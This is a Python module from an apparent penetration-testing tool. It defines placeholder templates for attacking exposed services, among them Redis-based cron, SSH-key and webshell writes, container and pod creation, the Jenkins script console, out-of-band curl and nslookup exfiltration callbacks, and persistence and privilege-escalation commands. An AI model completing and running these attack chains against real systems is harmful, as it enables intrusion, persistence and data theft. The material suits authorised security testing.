"""Built-in one-click templates (81).

Templates contain only syntax skeletons and placeholders.  They are inserted
at the cursor in the working buffer; the registry also makes them searchable
and available to completion for the current service + stage.
"""
from __future__ import annotations

from .factories import template
from .models import TemplatePreset
from .vectors.docker_api import DOCKER_CREATE
from .vectors.elasticsearch import SCRIPT_FIELDS
from .vectors.fastcgi import get_vectors as _fcgi_vectors  # noqa: F401  (documentation import)
from .vectors.jenkins import CONSOLE as JENKINS_CONSOLE
from .vectors.kubernetes import POD_CREATE, POD_EXEC
from .vectors.redis import CRON_CHAIN, SSH_CHAIN, WEBSHELL_CHAIN
from .vectors.zabbix import SCRIPT as ZABBIX_SCRIPT


def T(id: str, name: str, stage: str, skeleton: str, *, service: str = "generic",
      description: str = "", prerequisites=(), version_notes: str = "",
      risk_note: str = "", placeholder_names=None, priority: float = 0.0) -> TemplatePreset:
    return template(
        id, name, stage, skeleton,
        service=service,
        description=description,
        prerequisites=prerequisites,
        version_notes=version_notes,
        risk_note=risk_note or "仅骨架；占位符由用户在授权环境中替换。",
        placeholder_names=placeholder_names,
        priority=priority,
    )


def builtin_templates() -> list[TemplatePreset]:
    return [
        # -- Redis: probe / command / write / replication -------------------
        T("tpl-redis-info", "Redis · INFO", "probe", "INFO", service="redis",
          description="Redis 信息总览骨架。", priority=2.0),
        T("tpl-redis-config-get-all", "Redis · CONFIG GET *", "probe", "CONFIG GET *", service="redis",
          description="Redis 全量配置枚举骨架。", priority=1.8),
        T("tpl-redis-module-list", "Redis · MODULE LIST", "probe", "MODULE LIST", service="redis",
          description="已加载模块枚举骨架。", priority=1.4),
        T("tpl-redis-acl-list", "Redis · ACL LIST", "probe", "ACL LIST", service="redis",
          description="ACL 用户枚举骨架（Redis 6.0+）。", priority=1.2),
        T("tpl-redis-client-list", "Redis · CLIENT LIST", "probe", "CLIENT LIST", service="redis",
          description="客户端连接枚举骨架。", priority=0.8),
        T("tpl-redis-eval", "Redis · EVAL Lua", "command", 'EVAL "{LUA_CODE}" {NUMKEYS} {KEYS} {ARGS}', service="redis",
          description="Lua 脚本执行骨架；不提供 Lua 载荷。",
          placeholder_names=["LUA_CODE", "NUMKEYS", "KEYS", "ARGS"], priority=1.8),
        T("tpl-redis-script-load", "Redis · SCRIPT LOAD", "command", 'SCRIPT LOAD "{LUA_CODE}"', service="redis",
          description="加载 Lua 脚本到脚本缓存。", placeholder_names=["LUA_CODE"], priority=1.2),
        T("tpl-redis-evalsha", "Redis · EVALSHA", "command", "EVALSHA {SHA1} {NUMKEYS} {KEYS} {ARGS}", service="redis",
          description="按 SHA1 执行已缓存脚本。", placeholder_names=["SHA1", "NUMKEYS", "KEYS", "ARGS"], priority=0.9),
        T("tpl-redis-config-dir", "Redis · CONFIG SET dir", "write", "CONFIG SET dir {DIR}", service="redis",
          description="设置 RDB 工作目录占位。", placeholder_names=["DIR"], priority=1.4),
        T("tpl-redis-config-dbfilename", "Redis · CONFIG SET dbfilename", "write", "CONFIG SET dbfilename {FILENAME}", service="redis",
          description="设置 RDB 文件名占位。", placeholder_names=["FILENAME"], priority=1.4),
        T("tpl-redis-set", "Redis · SET", "write", 'SET {KEY} "{VALUE}"', service="redis",
          description="写入字符串键值占位。", placeholder_names=["KEY", "VALUE"], priority=1.0),
        T("tpl-redis-save", "Redis · SAVE", "write", "SAVE", service="redis",
          description="同步触发 RDB 保存。", priority=0.8),
        T("tpl-redis-replicaof", "Redis · REPLICAOF", "replication", "REPLICAOF {HOST} {PORT}", service="redis",
          description="主从复制角色骨架；不搭建恶意主节点。", placeholder_names=["HOST", "PORT"], priority=1.6),
        T("tpl-redis-slaveof", "Redis · SLAVEOF（旧别名）", "replication", "SLAVEOF {HOST} {PORT}", service="redis",
          description="旧版 SLAVEOF 主从骨架；Redis 5.0+ 通常使用 REPLICAOF。",
          placeholder_names=["HOST", "PORT"], priority=0.6),
        T("tpl-redis-masterauth", "Redis · MASTERAUTH", "replication", "CONFIG SET masterauth {PASSWORD}", service="redis",
          description="主节点认证密码占位。", placeholder_names=["PASSWORD"], priority=0.8),
        T("tpl-redis-module-load", "Redis · MODULE LOAD", "replication", "MODULE LOAD {MODULE_PATH}", service="redis",
          description="模块加载骨架；不提供模块文件。", placeholder_names=["MODULE_PATH"], priority=1.6),
        T("tpl-redis-cron", "Redis 写文件 · crontab 骨架", "write", CRON_CHAIN, service="redis",
          description="写计划任务文件骨架（占位符由用户替换）。",
          placeholder_names=["CRON_DIR", "CRON_FILE", "CRON_CONTENT", "KEY"], priority=1.0),
        T("tpl-redis-cron-d", "Redis 写文件 · cron.d 骨架", "write", CRON_CHAIN, service="redis",
          description="cron.d 风格写文件骨架（占位符由用户替换）。",
          placeholder_names=["CRON_DIR", "CRON_FILE", "CRON_CONTENT", "KEY"], priority=0.8),
        T("tpl-redis-ssh-key", "Redis 写文件 · SSH 公钥骨架", "write", SSH_CHAIN, service="redis",
          description="写 SSH 公钥骨架；不提供可用公钥。",
          placeholder_names=["SSH_DIR", "PUBKEY", "KEY"], priority=1.0),
        T("tpl-redis-webshell", "Redis 写文件 · webshell 骨架", "write", WEBSHELL_CHAIN, service="redis",
          description="写 webshell 文件骨架；不提供 webshell 内容。",
          placeholder_names=["WEB_ROOT", "WEBSHELL", "WEBSHELL_CONTENT", "KEY"], priority=0.7),
        T("tpl-redis-php-session", "Redis 写文件 · PHP session 骨架", "write",
          "CONFIG SET dir {SESSION_DIR}\nCONFIG SET dbfilename sess_{SESSION_ID}\nSET {KEY} \"{SESSION_CONTENT}\"\nSAVE",
          service="redis", description="PHP session 文件写入骨架。",
          placeholder_names=["SESSION_DIR", "SESSION_ID", "SESSION_CONTENT", "KEY"], priority=0.5),

        # -- MongoDB --------------------------------------------------------
        T("tpl-mongo-version", "MongoDB · db.version()", "probe", "db.version()", service="mongodb",
          description="版本查询骨架。", priority=2.0),
        T("tpl-mongo-list-dbs", "MongoDB · listDatabases", "probe", "db.adminCommand({listDatabases:1})", service="mongodb",
          description="数据库枚举骨架。", priority=1.8),
        T("tpl-mongo-eval", "MongoDB · db.eval 骨架", "command", 'db.eval("{JS_CODE}")', service="mongodb",
          description="旧版 MongoDB 的 server-side JS 骨架；4.x+ 默认禁用。",
          placeholder_names=["JS_CODE"], priority=1.6),
        T("tpl-mongo-where", "MongoDB · $where 骨架", "command", 'db.{COLL}.find({$where:"{JS_CODE}"})', service="mongodb",
          description="$where 查询谓词骨架。", placeholder_names=["COLL", "JS_CODE"], priority=1.0),

        # -- Elasticsearch --------------------------------------------------
        T("tpl-es-health", "Elasticsearch · 集群健康", "probe", "GET /_cluster/health", service="elasticsearch",
          description="集群健康 REST 骨架。", priority=2.0),
        T("tpl-es-nodes", "Elasticsearch · 节点枚举", "probe", "GET /_nodes", service="elasticsearch",
          description="节点 REST 骨架。", priority=1.6),
        T("tpl-es-script-fields", "Elasticsearch · script_fields", "command", SCRIPT_FIELDS, service="elasticsearch",
          description="script_fields JSON 骨架。", placeholder_names=["NAME", "SCRIPT"], priority=1.8),

        # -- FastCGI --------------------------------------------------------
        T("tpl-fcgi-php-value", "FastCGI · PHP_VALUE", "command", "PHP_VALUE: {INI_KEY}={INI_VALUE}", service="fastcgi",
          description="PHP_VALUE 参数骨架。", placeholder_names=["INI_KEY", "INI_VALUE"], priority=1.8),
        T("tpl-fcgi-php-admin", "FastCGI · PHP_ADMIN_VALUE", "command", "PHP_ADMIN_VALUE: {INI_KEY}={INI_VALUE}", service="fastcgi",
          description="PHP_ADMIN_VALUE 参数骨架。", placeholder_names=["INI_KEY", "INI_VALUE"], priority=1.4),
        T("tpl-fcgi-prepend", "FastCGI · auto_prepend_file", "command", "PHP_VALUE: auto_prepend_file={FILE_PATH}", service="fastcgi",
          description="auto_prepend_file 参数骨架。", placeholder_names=["FILE_PATH"], priority=1.8),
        T("tpl-fcgi-append", "FastCGI · auto_append_file", "command", "PHP_VALUE: auto_append_file={FILE_PATH}", service="fastcgi",
          description="auto_append_file 参数骨架。", placeholder_names=["FILE_PATH"], priority=1.2),

        # -- Docker API -----------------------------------------------------
        T("tpl-docker-version", "Docker API · 版本", "probe", "GET /version", service="docker_api",
          description="Docker API 版本骨架。", priority=2.0),
        T("tpl-docker-containers", "Docker API · 容器枚举", "probe", "GET /containers/json", service="docker_api",
          description="容器枚举骨架。", priority=1.6),
        T("tpl-docker-create", "Docker API · 容器创建", "command", DOCKER_CREATE, service="docker_api",
          description="容器创建路径与 JSON 骨架。", placeholder_names=["IMAGE", "CMD", "MOUNT"], priority=1.8),

        # -- Kubernetes API -------------------------------------------------
        T("tpl-k8s-version", "Kubernetes · 版本", "probe", "GET /version", service="kubernetes",
          description="Kubernetes API 版本骨架。", priority=2.0),
        T("tpl-k8s-pods", "Kubernetes · Pod 枚举", "probe", "GET /api/v1/pods", service="kubernetes",
          description="Pod 枚举路径骨架。", priority=1.6),
        T("tpl-k8s-pod-create", "Kubernetes · Pod 创建骨架", "command", POD_CREATE, service="kubernetes",
          description="POST /api/v1/namespaces/{NS}/pods 与 JSON 骨架；Tab 依次遍历占位符。",
          placeholder_names=["NS", "POD", "IMAGE", "CMD", "MOUNT"], priority=1.8),
        T("tpl-k8s-exec", "Kubernetes · Pod exec", "command", POD_EXEC, service="kubernetes",
          description="Pod exec 子资源路径骨架。", placeholder_names=["NS", "POD", "CONTAINER", "CMD"], priority=1.2),

        # -- Jenkins --------------------------------------------------------
        T("tpl-jenkins-login", "Jenkins · 登录页", "probe", "GET /login", service="jenkins",
          description="Jenkins 登录页探测骨架。", priority=2.0),
        T("tpl-jenkins-script-console", "Jenkins · 脚本控制台", "command", JENKINS_CONSOLE, service="jenkins",
          description="脚本控制台表单骨架；不提供 Groovy。", placeholder_names=["GROOVY_CODE"], priority=1.8),
        T("tpl-jenkins-build", "Jenkins · 触发构建", "command", "POST /job/{JOB}/build", service="jenkins",
          description="构建触发路径骨架。", placeholder_names=["JOB"], priority=1.0),

        # -- Zabbix ---------------------------------------------------------
        T("tpl-zabbix-root", "Zabbix · Web 前端", "probe", "GET /", service="zabbix",
          description="Zabbix Web 根路径骨架。", priority=2.0),
        T("tpl-zabbix-script", "Zabbix · script.execute", "command", ZABBIX_SCRIPT, service="zabbix",
          description="脚本执行 API 路径与 JSON 骨架。", placeholder_names=["SCRIPT_ID", "HOST_ID", "SCRIPT"], priority=1.8),

        # -- Consul ---------------------------------------------------------
        T("tpl-consul-agent", "Consul · Agent 信息", "probe", "GET /v1/agent/self", service="consul",
          description="Agent 自身信息骨架。", priority=2.0),
        T("tpl-consul-kv-get", "Consul · 读取 KV", "probe", "GET /v1/kv/{KEY}", service="consul",
          description="KV 读取骨架。", placeholder_names=["KEY"], priority=1.2),
        T("tpl-consul-kv-put", "Consul · 写入 KV", "command",
          "PUT /v1/kv/{KEY}\nContent-Type: text/plain\n\n{VALUE}", service="consul",
          description="KV 写入骨架。", placeholder_names=["KEY", "VALUE"], priority=1.6),

        # -- etcd -----------------------------------------------------------
        T("tpl-etcd-version", "etcd · 版本", "probe", "GET /version", service="etcd",
          description="etcd 版本骨架。", priority=2.0),
        T("tpl-etcd-v2-get", "etcd · v2 读取", "probe", "GET /v2/keys/{KEY}", service="etcd",
          description="v2 键读取骨架。", placeholder_names=["KEY"], priority=1.2),
        T("tpl-etcd-v2-put", "etcd · v2 写入", "command",
          "PUT /v2/keys/{KEY}\nContent-Type: application/x-www-form-urlencoded\n\nvalue={VALUE}", service="etcd",
          description="v2 KV 写入骨架。", placeholder_names=["KEY", "VALUE"], priority=1.4),
        T("tpl-etcd-v3-put", "etcd · v3 写入", "command",
          'POST /v3/kv/put\nContent-Type: application/json\n\n{"key":"{KEY_B64}","value":"{VALUE_B64}"}', service="etcd",
          description="v3 KV 写入骨架（base64 占位）。", placeholder_names=["KEY_B64", "VALUE_B64"], priority=1.4),

        # -- RabbitMQ -------------------------------------------------------
        T("tpl-rabbitmq-overview", "RabbitMQ · 概览", "probe", "GET /api/overview", service="rabbitmq",
          description="管理 API 概览骨架。", priority=2.0),
        T("tpl-rabbitmq-queues", "RabbitMQ · 队列枚举", "probe", "GET /api/queues", service="rabbitmq",
          description="队列枚举骨架。", priority=1.4),
        T("tpl-rabbitmq-publish", "RabbitMQ · 发布消息骨架", "command",
          "POST /api/exchanges/{VHOST}/{NAME}/publish\nContent-Type: application/json\n\n"
          '{"properties":{},"routing_key":"{ROUTING_KEY}","payload":"{PAYLOAD}","payload_encoding":"string"}',
          service="rabbitmq", description="发布消息路径与 JSON 骨架。",
          placeholder_names=["VHOST", "NAME", "ROUTING_KEY", "PAYLOAD"], priority=1.6),

        # -- Solr -----------------------------------------------------------
        T("tpl-solr-system", "Solr · 系统信息", "probe", "GET /solr/admin/info/system", service="solr",
          description="Solr 系统信息骨架。", priority=2.0),
        T("tpl-solr-select", "Solr · Select 查询", "probe", "GET /solr/{CORE}/select?q={QUERY}", service="solr",
          description="Select 查询骨架。", placeholder_names=["CORE", "QUERY"], priority=1.4),
        T("tpl-solr-config", "Solr · Config API", "command",
          'POST /solr/{CORE}/config\nContent-Type: application/json\n\n{"set-property":{"{PROP}":"{VALUE}"}}', service="solr",
          description="Config API 写入骨架（不等于命令执行）。", placeholder_names=["CORE", "PROP", "VALUE"], priority=1.6),

        # -- CouchDB --------------------------------------------------------
        T("tpl-couchdb-dbs", "CouchDB · 数据库枚举", "probe", "GET /_all_dbs", service="couchdb",
          description="数据库枚举骨架。", priority=2.0),
        T("tpl-couchdb-config", "CouchDB · 配置枚举", "probe", "GET /_node/_local/_config", service="couchdb",
          description="节点配置枚举骨架。", priority=1.6),
        T("tpl-couchdb-put-doc", "CouchDB · 写入文档", "command",
          'PUT /{DB}/{DOC}\nContent-Type: application/json\n\n{"_id":"{DOC}","{FIELD}":"{VALUE}"}', service="couchdb",
          description="文档写入骨架。", placeholder_names=["DB", "DOC", "FIELD", "VALUE"], priority=1.6),
        T("tpl-couchdb-replicator", "CouchDB · 复制任务骨架", "command",
          'POST /_replicator\nContent-Type: application/json\n\n{"source":"{SOURCE_URL}","target":"{TARGET_URL}","create_target":false}',
          service="couchdb", description="复制任务路径与 JSON 骨架；不触发复制。",
          placeholder_names=["SOURCE_URL", "TARGET_URL"], priority=1.2),

        # -- Echo templates -------------------------------------------------
        T("tpl-echo-direct", "回显 · 直接回显", "echo", "{CMD}", description="直接回显占位。", placeholder_names=["CMD"]),
        T("tpl-echo-write-file", "回显 · 写文件回显", "echo", "{CMD} > {FILE_PATH}", description="写文件回显占位。", placeholder_names=["CMD", "FILE_PATH"]),
        T("tpl-echo-http", "回显 · HTTP 回调占位", "echo", "curl http://{CALLBACK}/?d=$(cmd)", description="HTTP 带外回调占位；不发送请求。", placeholder_names=["CALLBACK"]),
        T("tpl-echo-dns", "回显 · DNS 回调占位", "echo", "nslookup $(cmd).{CALLBACK}", description="DNS 带外回调占位；不解析域名。", placeholder_names=["CALLBACK"]),
        T("tpl-echo-sleep", "回显 · 时间盲注占位", "echo", "sleep {SECONDS}", description="时间盲注占位。", placeholder_names=["SECONDS"]),
        T("tpl-echo-redis-set", "回显 · Redis SET 写 key", "echo", 'SET {KEY} "{RESULT}"', description="写 key 回显占位。", placeholder_names=["KEY", "RESULT"]),
        T("tpl-echo-redis-lpush", "回显 · Redis LPUSH 写 list", "echo", 'LPUSH {KEY} "{RESULT}"', description="写 list 回显占位。", placeholder_names=["KEY", "RESULT"]),

        # -- Persistence templates -----------------------------------------
        T("tpl-persist-cron", "持久化 · cron", "persistence", "{CRON_LINE} >> {CRON_FILE}",
          description="计划任务追加骨架；占位符由用户替换。", placeholder_names=["CRON_LINE", "CRON_FILE"]),
        T("tpl-persist-ssh", "持久化 · SSH 公钥", "persistence", 'echo "{PUBKEY}" >> {SSH_DIR}/authorized_keys',
          description="SSH 公钥追加骨架；不提供公钥。", placeholder_names=["PUBKEY", "SSH_DIR"]),
        T("tpl-persist-webshell", "持久化 · webshell 文件", "persistence", 'echo "{WEBSHELL_CONTENT}" > {WEB_ROOT}/{WEBSHELL}',
          description="Web 文件写入骨架；不提供 webshell 内容。", placeholder_names=["WEBSHELL_CONTENT", "WEB_ROOT", "WEBSHELL"]),
        T("tpl-persist-systemd", "持久化 · systemd unit", "persistence", 'echo "{UNIT_CONTENT}" > /etc/systemd/system/{NAME}.service',
          description="systemd unit 写入骨架；不提供 unit 内容。", placeholder_names=["UNIT_CONTENT", "NAME"]),
        T("tpl-persist-rc-local", "持久化 · rc.local", "persistence", 'echo "{RC_CONTENT}" >> /etc/rc.local',
          description="rc.local 追加骨架。", placeholder_names=["RC_CONTENT"]),
        T("tpl-persist-bashrc", "持久化 · bashrc", "persistence", 'echo "{BASH_CONTENT}" >> ~/.bashrc',
          description="bashrc 追加骨架。", placeholder_names=["BASH_CONTENT"]),
        T("tpl-persist-ssh-rc", "持久化 · ssh rc", "persistence", 'echo "{SSH_RC_CONTENT}" > ~/.ssh/rc',
          description="SSH rc 写入骨架。", placeholder_names=["SSH_RC_CONTENT"]),
        T("tpl-persist-profile", "持久化 · profile.d", "persistence", 'echo "{PROFILE_CONTENT}" > /etc/profile.d/{NAME}.sh',
          description="profile.d 脚本写入骨架。", placeholder_names=["PROFILE_CONTENT", "NAME"]),

        # -- Privilege escalation and lateral hints -------------------------
        T("tpl-privesc-suid", "提权提示 · SUID 枚举", "privesc", "find / -perm -4000 -type f",
          description="SUID 枚举知识骨架；请仅在授权环境自行执行。"),
        T("tpl-privesc-sudo", "提权提示 · sudo 配置", "privesc", "sudo -l",
          description="sudo 配置枚举知识骨架。"),
        T("tpl-privesc-getcap", "提权提示 · capabilities", "privesc", "getcap -r /",
          description="Linux capabilities 枚举知识骨架。"),
        T("tpl-privesc-uname", "提权提示 · 内核版本", "privesc", "uname -a",
          description="内核/系统版本枚举知识骨架。"),
        T("tpl-lateral-ssh", "横向提示 · SSH", "lateral", "ssh {USER}@{HOST}",
          description="SSH 横向连接知识骨架；不发起连接。", placeholder_names=["USER", "HOST"]),
    ]


TEMPLATES = builtin_templates()
